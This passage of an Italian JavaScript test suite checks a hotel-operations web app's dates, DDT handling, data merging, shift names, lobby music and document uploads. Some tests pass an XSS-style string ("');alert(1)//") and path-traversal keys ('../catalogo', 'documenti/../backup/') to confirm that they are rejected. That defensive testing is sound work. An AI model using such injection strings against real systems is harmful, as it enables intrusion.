  ok('6 gennaio, fino a sera: addobbato', f(new Date(2027, 0, 6, 23, 59)), true);
  ok('7 gennaio: normale', f(new Date(2027, 0, 7, 0, 0)), false);
  // 24/12/2026: le palline appese ai titoli coprivano «Mancano: …» dell'Upload Center.
  var up = (leggi('index.html').match(/<div class="nav-section"[^>]*>(?=\s*(?:<[^>]*>\s*)*Upload Center)/i) || [''])[0];
  ok('Upload Center: niente palline sopra «Mancano»', /space-between/.test(up) && s.indexOf('.nav-section[style*="space-between"]::before{display:none;}') > 0, true);
  var sp = (s.match(/@keyframes augSpark\{.*/) || [''])[0];
  ok('luccichio: una stellina per ogni titolo, senza prendere i clic', s.indexOf("nav.querySelectorAll('.nav-section').forEach") > 0 && /aug-spark\{[^}]*pointer-events:none[^}]*animation:augSpark [^}]*infinite/.test(s), true);
  ok('luccichio: si accende a turno sulle tre palline', (sp.match(/opacity:1;transform:(translate\([^)]*\) )?/g) || []).join('|'), 'opacity:1;transform:translate(-15px,-5px) |opacity:1;transform:|opacity:1;transform:translate(15px,-5px) ');
  ok('luccichio: niente dove le palline non ci sono', s.indexOf('[style*="space-between"] .aug-spark{display:none;}') > 0, true);
  ['index.html', 'compass-ops.html'].forEach(function (p) {
    ok(p + ': il menu ha logo e voci dove si appende il festone', /<aside class="sidebar">\s*<div class="logo"[\s\S]*?<nav class="nav">/.test(leggi(p)), true);
  });
})();

// ---------------------------------------------------------------------------
sez('Cambio d\'anno (01/01/2027)');
(function () {
  var D = function (a, m, g) { return new Date(a, m - 1, g, 12); }, v = function (x) { return x.checkin + ' ' + x.checkout; };
  var pag = leggi('registration-galleria.html'), i = pag.indexOf('function _rcSoggiorno'), src = pag.slice(i, pag.indexOf('\n}\n', i) + 2);
  var gal = eval('(' + src + ')');
  ok('soggiorno: la funzione della Galleria e\' identica a quella di Compass', leggi('app.js').indexOf(src) > 0 && src.length > 400, true);
  [['Compass', _rcSoggiorno], ['Galleria', gal]].forEach(function (x) {
    ok(x[0] + ': arrivo a dicembre, partenza a gennaio', v(x[1]('30/12', '2/1', D(2026, 12, 30))), '30/12/2026 02/01/2027');
    ok(x[0] + ': documento di gennaio, arrivato a dicembre', v(x[1]('30/12', '2/1', D(2027, 1, 1))), '30/12/2026 02/01/2027');
    ok(x[0] + ': tutto a gennaio', v(x[1]('1/1', '3/1', D(2027, 1, 1))), '01/01/2027 03/01/2027');
    ok(x[0] + ': data gia\' con l\'anno, e una mancante', v(x[1]('05/01/2027', '', D(2027, 1, 1))), '05/01/2027 ');
  });
  ok('le notti a cavallo d\'anno si contano', rcCalcNights('30/12/2026', '02/01/2027'), 3);
  ok('lettura del PDF arrivi: notti giuste', (function () { var g = rcParseGuests('Arrivi - 30/12/2026 204 / PC Standard ROSSI MARIO 2 BB 30/12 - 2/1')[0]; return g ? v(g) : 'nessuno'; })(), '30/12/2026 02/01/2027');
  var pa = arriviData, pg = guestsData;
  arriviData = _prenArriviData([{ ospite: 'BIANCHI ANNA', arrivo: '2026-12-31', partenza: '2027-01-02', alloggio: '204 / PC Standard', camera: '204', pax: 1, tratt: 'BB', struttura: 'BH', origine: 'Booking.com', codice: 'B 1' }], '2026-12-31');
  guestsData = []; rcAggiornaDaArrivi(false);
  ok('card dagli arrivi del 31 dicembre: partenza nel 2027', guestsData[0] && v(guestsData[0]), '31/12/2026 02/01/2027');
  arriviData = pa; guestsData = pg;
  // Piano senza data di stampa: vale il giorno del caricamento, e solo leggendo il PDF
  ok('Piano senza data di stampa: ogni giorno col suo anno', _pianoAnni({ giorni: [{ data: '31/12/2027' }, { data: '01/01/2027' }] }, D(2027, 1, 1)).giorni.map(function (g) { return g.data; }).join(), '31/12/2026,01/01/2027');
  ok('…ma uno gia\' salvato non si tocca', _pianoAnni({ giorni: [{ data: '31/12/2027' }] }).giorni[0].data, '31/12/2027');
  // Anno di un DDT letto male
  var sh = leggi('ddt-shared.js'), k = sh.indexOf('function ddtAnnoGiusto'), A = eval('(' + sh.slice(k, sh.indexOf('\n}\n', k) + 2) + ')');
  var a = function (s, o) { var r = A(s, o); return r.data + (r.nota ? ' corretto' : ''); };
  ok('DDT di fine dicembre letto col 2027', a('30/12/2027', D(2027, 1, 1)), '30/12/2026 corretto');
  ok('DDT di gennaio letto col 2026', a('04/01/2026', D(2027, 1, 5)), '04/01/2027 corretto');
  ok('il caso vero: 30/11/2025 caricato il 02/12/2026', a('30/11/2025', D(2026, 12, 2)), '30/11/2026 corretto');
  ok('DDT di dicembre caricato a gennaio: non si tocca', a('30/12/2026', D(2027, 1, 4)), '30/12/2026');
  ok('DDT vecchi caricati a ritroso: non si toccano', a('05/01/2026', D(2026, 7, 5)) + ' ' + a('10/06/2025', D(2027, 1, 5)), '05/01/2026 10/06/2025');
  ok('anno a due cifre, data vuota o illeggibile', a('3/1/27', D(2027, 1, 5)) + '|' + a(null) + '|' + a('boh'), '03/01/2027||boh');
  ok('la correzione e\' in tutte e tre le maschere', ['app.js', 'breakfast.html', 'inventory.html'].filter(function (f) { return !/ddtAnnoGiusto\(parsed\.data/.test(leggi(f)); }).join(), '');
  // Spese Fornitori: si torna al 2026
  var pm = _ddtMonth, ps = ddtRenderSpese, pl = ddtRenderList; ddtRenderSpese = ddtRenderList = function () {};
  _ddtMonth = '2027-01'; ddtNavAnno(-1); var ind = _ddtMonth; ddtNavAnno(1);
  ok('Spese Fornitori: frecce dell\'anno', ind + ' ' + _ddtMonth, '2026-01 2027-01');
  ddtRenderSpese = ps; ddtRenderList = pl; _ddtMonth = pm;
  ok('Spese Fornitori: i mesi sono quelli dell\'anno aperto, non di oggi', /(const|var) curYear=\+mon\.slice\(0,4\)/.test(String(ddtRenderSpese)) && /\$\{annoNav\}\$\{monthRow\}/.test(String(ddtRenderSpese)), true);
})();

// ── Altri difetti (01/01/2027) ──
// Rimettere il valore di prima dopo che un'altra postazione l'aveva cambiato non scriveva niente.
sez('Una scelta fatta a mano si scrive sempre');
(function () {
  var vera = kvSet, partite = [], K = 'qm_prova_mano';
  kvSet = function (k, v) { if (_kvUltimo[k] === v) return 'saltata'; _kvUltimo[k] = v; partite.push(v); return 'scritta'; };
  _kvUltimo[K] = 'A';
  ok('giro automatico: uguale all\'ultima, non si riscrive', kvSet(K, 'A'), 'saltata');
  ok('scelta a mano: si scrive anche se uguale all\'ultima', kvSetMano(K, 'A') + ' ' + partite.join(), 'scritta A');
  kvSet = vera; delete _kvUltimo[K];
  [[miniappToggleRich, 'Richieste'], [miniappToggleGalleria, 'Compass OPS'], [miniappToggleRc, 'Registration'], [miniappToggleApp, 'app'], [miniappToggleTurnazione, 'turnazione'],
   [miniappSaveBkfBannerToKV, 'avvisi Breakfast'], [_qmSalvaArchivio, 'archivi'], [_hkpNScrivi, 'Operativa HKP'], [ovMarkRoomPronta, 'camera pronta']].forEach(function (x) {
    var s = String(x[0]); ok('a mano: ' + x[1], /kvSetMano\(/.test(s) && !/kvSet\(/.test(s), true);
  });
  ok('elenchi condivisi: a mano sempre, nei giri no', /\(giro\?kvSet:kvSetMano\)\(key/.test(String(_qmElencoSalva)) && /_qmElencoSalva\(key,vuoto,dopo,true\)/.test(String(_qmElencoAggiorna)), true);
  ok('cancellando una chiave si dimentica l\'ultima scrittura', /delete _kvUltimo\['qm_'\+k\]/.test(String(LS.del)), true);
  ['breakfast.html', 'inventory.html'].forEach(function (f) {
    var t = leggi(f);
    ok(f + ': come Compass', /if\(!giro\)delete _qmKvUltimo\[key\];/.test(t) && /_qmElencoSalva\(key,vuoto,dopo,true\)/.test(t), true);
  });
  ok('Inventario: DDT salvati a mano', /delete _qmKvUltimo\[INV_DDT_KEY\]/.test(leggi('inventory.html')), true);
})();

sez('DDT già caricato: si avvisa');
(function () {
  var sh = leggi('ddt-shared.js'), k = sh.indexOf('function ddtDoppio'), F = eval('(' + sh.slice(k, sh.indexOf('\n}\n', k) + 2) + ')');
  var n = function (s) { return /sdm/i.test(s) ? 'SDM' : s; }, T = [{ id: 'a', fornitore: 'SDM', numero_ddt: '10240', data: '03/09/2026', totale_ordine: 163.42 }];
  var c = function (d) { var x = F(T, d, n); return x ? x.id : ''; };
  ok('stesso fornitore e numero, scritti diversi', c({ fornitore: 'S.D.M. sdm srl', numero_ddt: ' 010240 ', data: '03/09/2026', totale_ordine: 1 }), 'a');
  ok('il caso vero: anno letto male, stesso totale', c({ fornitore: 'SDM', numero_ddt: '10240', data: '03/09/2025', totale_ordine: 163.42 }), 'a');
  ok('stesso numero un altro anno e altro totale: è un altro documento', c({ fornitore: 'SDM', numero_ddt: '10240', data: '03/09/2027', totale_ordine: 50 }), '');
  ok('altro fornitore', c({ fornitore: 'MARR', numero_ddt: '10240', data: '03/09/2026', totale_ordine: 163.42 }), '');
  ok('senza numero non si indovina', c({ fornitore: 'SDM', numero_ddt: '', data: '03/09/2026', totale_ordine: 163.42 }), '');
  ok('senza data si avvisa', c({ fornitore: 'SDM', numero_ddt: '10240', data: '' }), 'a');
  ok('avviso nelle tre maschere, mai in modifica', /_ddtEditingId\?null:ddtDoppio\(/.test(String(ddtConfirmSave)) && /_ddtEditingId\?null:ddtDoppio\(/.test(leggi('breakfast.html')) && /ddtDoppio\(invDdtTutti\(\), rec, invDdtNorm\)/.test(leggi('inventory.html')), true);
})();

// Dati scritti per intero da più postazioni (01/01/2027, secondo giro «altri bug»).
sez('Più postazioni sullo stesso dato: niente si sovrascrive');
(function () {
  var t = leggi('controllo-mattino.html'), i = t.indexOf('function _cmFondi('), D = { visited: false, bottiglia: 'consumata', checks: { a: true }, pronta: null };
  var F = new Function('_qmTre', '_defaultRoom', t.slice(i, t.indexOf('\n}\n', i) + 2) + ';return _cmFondi;')(_qmTre, function () { return JSON.parse(JSON.stringify(D)); });
  var c = function (x) { return Object.assign(JSON.parse(JSON.stringify(D)), x); }, B = { 'Art 1': c({}), 'Art 2': c({}) };
  var r = F(B, { 'Art 1': c({ visited: true }), 'Art 2': c({}) }, { 'Art 1': c({ pronta: true }), 'Art 2': c({ pronta: true }), 'Art 3': c({}) });
  ok('Culligan: la camera segnata da Compass resta', r['Art 2'].pronta, true);
  ok('Culligan: stessa camera da due parti, restano tutte e due', r['Art 1'].visited + ' ' + r['Art 1'].pronta, 'true true');
  ok('Culligan: camera aggiunta altrove', !!r['Art 3'], true);
  ok('Culligan: mai vista prima, non vince quella vuota', F({}, { 'Art 4': c({}) }, { 'Art 4': c({ pronta: true }) })['Art 4'].pronta, true);
  ok('Culligan: giro azzerato altrove', Object.keys(F(B, B, {})).length, 0);
  ok('Culligan: si salva nel giorno del giro aperto, non in quello di adesso', /const giorno=_cmGiorno/.test(t) && !/qmKvSet\(_todayKey\(\)/.test(t), true);
  ok('Culligan: giorno nuovo, si riparte', /if\(_todayKey\(\)!==_cmGiorno\)\{if\(!_roomSnapshotRoom\)location\.reload\(\)/.test(t), true);
  var m = String(ovMarkRoomPronta);
  ok('camera pronta da Overview: senza lettura non si scrive', /if\s*\(!r\.ok\)\s*throw/.test(m) && !/localStorage\.getItem/.test(m), true);
  ok('interruttori delle app: si rilegge e si cambia solo quello', /kv\/get\?key=qm_app_status/.test(String(miniappToggleApp)) && /\[key\]:\s*!on/.test(String(miniappToggleApp)), true);
  ok('gruppi, note e categorie: fusione', /_qmElencoSalva\('qm_bkfGroups'/.test(String(bkfSaveOps)) && /_qmElencoSalva\('qm_bkfNotes'/.test(String(bkfSaveOps)) && /_qmElencoSalva\(SPESE_CAT_OVERRIDE_KEY/.test(String(speseCatSetOverride)), true);
  ok('…e sono fra gli elenchi condivisi', ['qm_bkfGroups', 'qm_bkfNotes', 'qm_spese_cat_override'].every(function (k) { return QM_ELENCHI_CONDIVISI.hasOwnProperty(k); }), true);
})();

sez('Correzioni fatte da un altro PC su dati senza orario, e cambio d\'ora (01/01/2027)');
(function () {
  var c = function (x) { return JSON.parse(JSON.stringify(x)); };
  var base = { dotazione: { sa: { Federa: 100, Viso: 50 } }, inizio: { sa: '01/09/2026' }, visite: [{ id: 'v1', nome: 'Prova Uno', scadenza: '2026-12-01' }, { id: 'v2', nome: 'Prova Due', scadenza: '2026-12-02' }] };
  var cloud = c(base); cloud.dotazione.sa.Federa = 120; cloud.visite[0].scadenza = '2027-12-01';
  var qui = c(base); qui.dotazione.sa.Viso = 60; qui.visite[1].scadenza = '2027-12-02';
  [['Compass', _qmFondiElenchi, _qmImpronte], ['Galleria', _grFondiElenchi, _grImpronte]].forEach(function (x) {
    var f = x[1](cloud, qui, new Set(), x[2](base)), n = x[0] + ': ';
    ok(n + 'la correzione dell\'altro PC resta (campo)', f.dotazione.sa.Federa, 120);
    ok(n + 'la correzione di qui resta (campo)', f.dotazione.sa.Viso, 60);
    ok(n + 'la correzione dell\'altro PC resta (scheda senza orario)', f.visite[0].scadenza, '2027-12-01');
    ok(n + 'la correzione di qui resta (scheda senza orario)', f.visite[1].scadenza, '2027-12-02');
    ok(n + 'riportare un valore com\'era non si perde', x[1]({ a: { q: 5 } }, { a: { q: 3 } }, new Set(), x[2]({ a: { q: 5 } })).a.q, 3);
    ok(n + 'prima lettura senza impronta: vale il cloud', x[1](cloud, qui, new Set(), { _mai: 1, _leggo: 1 }).dotazione.sa.Federa, 120);
    ok(n + 'salvando senza impronta: vale quello scritto qui', x[1](cloud, qui, new Set(), { _mai: 1 }).dotazione.sa.Federa, 100);
  });
  var g = { consumi: [{ id: 'k', v: 1 }], giri: [], dotazione: { ar: { Federa: 10 } }, inizio: { ar: '01/09/2026' }, fatture: { 'ar|2026-12': { q: { Federa: 1, Viso: 1 } } } };
  var gc = c(g); gc.dotazione.ar.Federa = 12; gc.inizio.ar = '02/09/2026'; gc.fatture['ar|2026-12'].q.Federa = 7; gc.consumi[0].v = 9;
  var gq = c(g); gq.fatture['ar|2026-12'].q.Viso = 4;
  var gf = _gbFondi(gc, gq, _grImpronte(_gbMigra(c(g))));
  ok('Galleria biancheria: dotazione, inizio e consumo corretti altrove', [gf.dotazione.ar.Federa, gf.inizio.ar, gf.consumi[0].v].join(), '12,02/09/2026,9');
  ok('Galleria biancheria: fattura, restano tutte e due le correzioni', gf.fatture['ar|2026-12'].q.Federa + ' ' + gf.fatture['ar|2026-12'].q.Viso, '7 4');
  // Ora legale: il 28/03/2027 dura 23 ore, il 25/10/2026 ne dura 25.
  var eraG = _gb; _gb = { consumi: [], giri: [{ id: 'z', hotel: 'ar', data: '26/03/2027', consegnato: {}, ricevuto: {}, ts: 1 }] };
  ok('cambio d\'ora: il giro di lunedi\' 29 marzo arriva a domenica 28', _gbFmt(_gbPeriodo('ar', '29/03/2027').al), '28/03/2027');
  _gb = eraG;
  ok('cambio d\'ora: nessun «24 ore fa» sui giorni della biancheria', [_biaPeriodo, _biaGiroCalPrec, _gbPeriodo, _gbGiroCalPrec].some(function (f) { return /getTime\(\)[-+]86400000/.test(String(f)); }), false);
  ok('cambio d\'ora: giorni dei resi arrotondati', /Math\.floor\(\(oggi-rif\)/.test(String(_resiGiorniDaUltimoRitiro) + String(_grGiorniDaUltimoRitiro)), false);
})();

ok('Inventario: 1,5 vale uno e mezzo, testo e negativi no', [_invQtaLetta('1,5'), _invQtaLetta('1.5'), _invQtaLetta('0'), _invQtaLetta('-2'), _invQtaLetta(''), _invQtaLetta('3x')].join('|'), '1.5|1.5|0|||');
ok('Inventario: la correzione usa quella lettura', /_invQtaLetta\(val\)/.test(String(invEditQty)), true);
ok('distinte segnate: cloud non letto, non si scrive alla cieca', [_biaDistSegna, _gbDistSegna].every(function (f) { return /if\(!letto&&Object\.keys\(_\w+\)\.length>1\)return;[\s\S]*(kvSet|KvSet)\(/.test(String(f)); }), true);

sez('Extra numerati: sono nostri, non della ditta (01/01/2027)');
(function () {
  ok('Extra 1 A. è Anushka, Extra 2 R. è Roberta, Extra 3 resta', [_turnoNomeHK('EXTRA 1 A.'), _turnoNomeHK('Ditta 2 R.'), _turnoNomeHK('Ditta 3'), _gtuTNomeHK('Ditta 1 A.')].join('|'), 'Anushka|Roberta|Extra 3|Anushka');
  ok('la ditta resta la ditta', _turnoNomeHK('EXTRA') + ' ' + _turnoNomeHK('EXTRA 200'), 'Ditta Ditta 200');
  [_turniSenzaEsclusi, _gtuSenzaEsclusi].forEach(function (F, i) {
    var d = F({ giorni: [{ shifts: { 'Extra Lucia': 'SOUL N.', 'Extra Nora': '200', 'EXTRA': '200' } }, { shifts: { 'Extra Lucia': '', 'Extra Nora': 'SOUL' } }] }).giorni;
    ok((i ? 'OPS' : 'Compass') + ': extra col SOUL nostra, chi fa le 200 della ditta', Object.keys(d[0].shifts).sort().join() + '|' + Object.keys(d[1].shifts).sort().join(), 'Ditta,Ditta Nora,Extra Lucia|Ditta Nora,Extra Lucia');
  });
  ok('in tabella dopo Roberta, nel gruppo housekeeping', turniOrdinaAltri(['Basile G.', 'Ditta', 'Extra 3', 'Extra BKF', 'Roberta', 'Extra 1 A.']).join() + ' ' + _turniGruppoAltri('Extra 3') + _turniGruppoAltri('Extra BKF'), 'Roberta,Extra 1 A.,Extra 3,Ditta,Extra BKF,Basile G. 01');
  var box = { innerHTML: '' }, q0 = document.querySelectorAll, w0 = weekData, u0 = updateStaffPanelHeader, v0 = _turnoVista;
  try {
    document.querySelectorAll = function () { return [box]; }; updateStaffPanelHeader = function () {}; _turnoVista = null;
    weekData = _turniSenzaEsclusi({ giorni: [{ label: 'Ven 1', date: '2027-01-01', shifts: { 'Matarese A.': 'SOUL', 'Ditta 1 A.': 'SOUL N', 'Ditta 2 R.': 'R', 'Ditta 3': 'SOUL N.', 'Ditta 4': '', 'Ditta': '200' } }] });
    renderDay(0);
    ok('Turno di oggi: l\'extra in turno si vede', /Anushka/.test(box.innerHTML) && /Extra 3/.test(box.innerHTML), true);
    ok('Turno di oggi: chi non c\'e\' non e\' «non in servizio», la ditta no', /Roberta|Extra 4|Ditta/.test(box.innerHTML), false);
  } finally { document.querySelectorAll = q0; weekData = w0; updateStaffPanelHeader = u0; _turnoVista = v0; }
  ok('Crea turnazione: gli extra numerati non raddoppiano EXTRA A. e R.', _tcPersoneIniziali([], '2027-01-04', { giorni: [{ shifts: { 'Extra 3': 'SOUL', 'Anushka': 'SOUL', 'Matarese A.': 'SOUL' } }] }).some(function (p) { return /Extra 3/.test(p.nome); }), false);
})();

sez('Statistiche di turnazione: le date dicono l\'anno (01/01/2027)');
[['Compass', turniRenderStats], ['OPS', gtuRenderStats]].forEach(function (x) {
  ok(x[0] + ': «conteggio dal» e «fino al» con l\'anno', /m\[3\]\+'\/'\+m\[2\]\+'\/'\+m\[1\]/.test(String(x[1])) && /'\/'\+x\.getFullYear\(\)/.test(String(x[1])), true);
});

sez('Musica lobby: barra che scorre e animazioni leggere (01/01/2027)');
(function () {
  var mb = { style: {} }, mt = {}, g0 = document.getElementById, L = _musL[_musCur], B = _musBrani, I = _musIdx;
  try {
    _musL[_musCur] = { k: 'x', a: { duration: 200, currentTime: 31 } }; _musBrani = [{ k: 'x', durata: 200 }]; _musIdx = 0;
    document.getElementById = function (i) { return i === 'musMiniBar' ? mb : i === 'musMiniT' ? mt : null; };
    _musTempoOra();
  } finally { document.getElementById = g0; _musL[_musCur] = L; _musBrani = B; _musIdx = I; }
  ok('la barra non salta di un punto intero alla volta', mb.style.transform, 'scaleX(0.1550)');
})();

sez('Musica lobby: mescola da solo (01/01/2027)');
(function () {
  var K = []; for (var i = 0; i < 30; i++) K.push('brani/prova-' + i + '-100.mp3');
  var o = function (s, p) { return _musOrdineAuto(K, s, p); }, a = o('2027-01-01|5|0');
  ok('ci sono tutti, una volta sola', a.slice().sort(function (x, y) { return x - y; }).join() === K.map(function (k, i) { return i; }).join(), true);
  ok('stesso giorno e giro: stesso ordine (ricaricare non cambia)', o('2027-01-01|5|0').join() === a.join(), true);
  ok('altro giorno, altro giro, altro seme: ordine diverso', [o('2027-01-02|5|0'), o('2027-01-01|5|1'), o('2027-01-01|6|0')].every(function (x) { return x.join() !== a.join() && x[0] + '|' + x[1] !== a[0] + '|' + a[1]; }), true);
  ok('il brano in corso va in testa', o('2027-01-01|5|1', K[7])[0], 7);
  var g = _musGiroDa({ g: '2027-01-01', s: 5, n: 3, p: 'x' }, '2027-01-02', 5, 'y');
  ok('giorno nuovo: giro da capo dal brano in corso', g.n + g.p, '0y');
  var S = { b: _musBrani, i: _musIdx, o: _musOrdine, p: _musPrepara, c: musCarica, m: _musMesc, pr: _musPref, n: _musNota }, chiesto = -1;
  try {
    _musBrani = K.map(function (k) { return { k: k, titolo: k, durata: 1 }; }); _musPrepara = function (n, j) { chiesto = j; }; musCarica = function () { return { then: function () {} }; };
    _musNota = function () {}; _musMesc = function () { return { on: true, seme: 5 }; };
    _musPref = function () { return { caso: false, ripeti: 'tutti' }; };
    _musIdx = -1; _musOrdine = _musNuovoOrdine(-1); var primo = _musOrdine.join(); _musIdx = _musOrdine[29]; var ult = _musIdx;
    _musPreparaProssimo();
    ok('ultimo brano: il giro dopo è in un altro ordine e non lo ripete', _musOrdine.join() !== primo && _musOrdine[0] === ult && chiesto === _musOrdine[1] && chiesto !== ult, true);
    ok('la finestra mostra i brani nell\'ordine in cui suonano', _musListaHtml(false).match(/data-i="(\d+)"/)[1], String(ult));
    ok('la pagina di gestione resta nell\'ordine del catalogo', _musListaHtml(true).match(/data-i="(\d+)"/)[1], '0');
    _musPref = function () { return { caso: false, ripeti: 'no' }; }; _musIdx = _musOrdine[29]; var q = _musOrdine.join(); _musPreparaProssimo();
    ok('con Ripeti spento in fondo ci si ferma', _musOrdine.join() === q, true);
    _musMesc = function () { return { on: false, seme: 5 }; };
    ok('spento: si torna all\'ordine dell\'elenco', _musNuovoOrdine(3).slice(0, 4).join(), '0,1,2,3');
  } finally { _musBrani = S.b; _musIdx = S.i; _musOrdine = S.o; _musPrepara = S.p; musCarica = S.c; _musMesc = S.m; _musPref = S.pr; _musNota = S.n; try { localStorage.removeItem(MUS_GIRO_LOC); } catch (e) {} }
  ok('nella pagina: interruttore e «Mescola adesso»', /musMescola\(this\.checked\)/.test(String(musGestioneRender)) && /musMescolaOra\(\)/.test(String(musGestioneRender)), true);
})();

sez('Musica lobby: PC che suonano (01/01/2027)');
(function () {
  var M = 60000, T = new Date(2027, 0, 1, 14, 20).getTime(), s = _musSegServe;
  ok('parte: un segnale', s('suona', 60, null, null, T), true);
  ok('mentre suona: non prima di 10 minuti', s('suona', 60, { s: 'suona', vol: 60, t: T }, null, T + 9 * M), false);
  ok('mentre suona: dopo 10 minuti sì', s('suona', 60, { s: 'suona', vol: 60, t: T }, null, T + 10 * M), true);
  ok('volume cambiato: un segnale', s('suona', 30, { s: 'suona', vol: 60, t: T }, null, T + M), true);
  ok('pausa: un segnale solo', s('pausa', 60, { s: 'suona', vol: 60, t: T }, null, T) + '|' + s('pausa', 60, { s: 'pausa', vol: 60, t: T }, null, T + 99 * M), 'true|false');
  ok('mai suonato: nessun segnale', s('pausa', 60, null, null, T), false);
  ok('scheda ferma: zitta se ne suona un\'altra', s('pausa', 60, null, { s: 'suona', t: T }, T + 9 * M), false);
  ok('riaperto dopo essersi spento: dice pausa', s('pausa', 60, null, { s: 'suona', t: T }, T + 60 * M), true);
  var h = function (p, d) { return _musPcHtml([Object.assign({ id: 'prova123', nome: 'Reception', s: 'suona', vol: 60, titolo: 'Brano <b>', t: T }, p)], T + d * M, ''); };
  ok('in ascolto col volume', /In ascolto · volume 60%/.test(h({}, 11)), true);
  ok('titolo protetto', /Brano <b>/.test(h({}, 1)), false);
  ok('oltre 15 minuti: nessun segnale, non «in ascolto»', /Nessun segnale dalle 14:20/.test(h({}, 16)) && !/In ascolto/.test(h({}, 16)), true);
  ok('in pausa resta in pausa', /In pausa dalle 14:20/.test(h({ s: 'pausa' }, 120)), true);
  ok('altro giorno: con la data e l\'anno', /dal 01\/01\/2027, 14:20/.test(h({ s: 'pausa' }, 1440)), true);
  ok('Worker: segnale pulito', JSON.stringify(musicaAscoltoPulito({ id: 'prova123', nome: ' Reception\u0007', s: 'suona', titolo: 'A', vol: 400, x: 1 })), '{"id":"prova123","nome":"Reception","s":"suona","titolo":"A","vol":100}');
  ok('Worker: id o stato non validi = rifiutato', musicaAscoltoPulito({ id: '../catalogo', s: 'suona' }) === null && musicaAscoltoPulito({ id: 'prova123', s: 'x' }) === null, true);
  ok('da localhost non si manda niente', /_musLocale\(\)/.test(String(_musSegnala)), true);
})();

sez('Originali dei documenti dei fornitori (01/01/2027)');
(function () {
  ok('Worker: riconosce JPG e PDF dal contenuto', documentoTipo([0xFF, 0xD8, 0xFF, 0, 0]) + documentoTipo([0x25, 0x50, 0x44, 0x46, 0x2D]), 'jpgpdf');
  ok('Worker: il resto è rifiutato (HTML)', documentoTipo([0x3C, 0x68, 0x74, 0x6D, 0x6C]), '');
  var k = documentoChiave('../17_ab/c', 'pdf', 1e12);
  ok('Worker: la chiave resta in documenti/', documentoValido(k) && k.indexOf('documenti/17_abc-') === 0, true);
  ok('Worker: non si leggono brani o copie', documentoValido('backup/ultimo.json') || documentoValido('documenti/../backup/a.jpg'), false);
  var sh = leggi('ddt-shared.js'), pezzo = sh.slice(sh.indexOf('const DDT_ORIG_LATO'), sh.indexOf('function ddtOrigAllega')).replace(/\b(const|let) /g, 'var ').replace(/async function[\s\S]*?\n}\n/g, '');
  var F = eval('(function(){' + pezzo + ';return {h:ddtOrigHtml,s:_ddtOrigStato};})()');
  ok('con l\'originale: «Vedi originale»', /Vedi originale/.test(F.h({ id: '17_ab', orig: 'documenti/17_ab-x1.pdf' })), true);
  ok('senza: «Allega originale»', /Allega originale/.test(F.h({ id: '17_ab' })), true);
  ok('chiave strana: mai nella pagina', /alert/.test(F.h({ id: '17_ab', orig: "documenti/');alert(1)//.pdf" })), false);
  F.s['17_ab'] = 'carico'; ok('mentre carica lo dice', /Conservo/.test(F.h({ id: '17_ab' })), true);
  [['Compass', String(ddtConfirmSave)], ['Breakfast', leggi('breakfast.html')], ['Inventario', leggi('inventory.html')]].forEach(function (x) {
    ok(x[0] + ': prima salva il documento, poi manda l\'originale', /(ddtSave\(arr\)|ddtBkfSave\(arr\)|invDdtCambia\()[\s\S]*ddtOrigManda\(nuovoId/.test(x[1]), true);
  });
  ok('spazio: verde e ambra da 8 GB', _sisSpazio({ byte: 328e6, documenti: 1 }).t + _sisSpazio({ byte: 328e6 }).col + _sisSpazio({ byte: 81e8 }).col, '0,33 GB su 10 gratuitigreenamber');
  var g = ddtGet, nf = globalThis.ddtNormFornGeneric;
  try {
    if (!nf) globalThis.ddtNormFornGeneric = function (x) { return x; };
    ddtGet = function () { return [{ fornitore: 'LANA.POLI', hotel: 'sa', data: '01/12/2026', orig: 'documenti/a-1.pdf' }, { fornitore: 'LANA.POLI', hotel: 'bh', data: '01/12/2026', orig: 'documenti/b-1.pdf' }, { fornitore: 'SDM', hotel: 'sa', data: '01/12/2026', orig: 'documenti/c-1.pdf' }, { fornitore: 'LANA.POLI', hotel: 'sa', data: '01/12/2026' }]; };
    ok('Fatturazione: solo la fattura di Raimondo di quella struttura e mese', _biaFattureOrig('sa', '2026-12').map(function (d) { return d.orig; }).join() + _biaFattureOrig('sa', '2026-11').length, 'documenti/a-1.pdf0');
  } finally { ddtGet = g; if (!nf) delete globalThis.ddtNormFornGeneric; }
})();

sez('Overview: numeri del giorno nella pagina, data sotto il titolo (01/01/2027)');
(function () {
  var h = leggi('index.html'), iB = h.indexOf('<div class="topbar">'), iC = h.indexOf('<div class="content">'), iV = h.indexOf('id="view-overview"'), iT = h.indexOf('id="staffPanelTitle"');
  var barra = h.slice(iB, iC), ov = h.slice(iV, iT);
  ok('nella barra non ci sono più i numeri', /id="kpi-/.test(barra), false);
  ok('i cinque numeri stanno in cima all\'Overview, prima del turno', ['kpi-occ-val', 'kpi-arrivi', 'kpi-partenze', 'kpi-fermate', 'kpi-booking-val', 'kpi-booking-chip', 'kpi-occ-bar'].filter(function (k) { return ov.indexOf('id="' + k + '"') < 0; }).join(), '');
  ok('la data sta sotto il titolo e si clicca, a destra solo l\'ora', /id="pageTitle"[\s\S]*id="todayDate"[\s\S]*class="topbar-right"><span class="topbar-ora" id="liveTime"><\/span><\/div>/.test(barra) && /toggleDatePopup/.test(barra), true);
})();
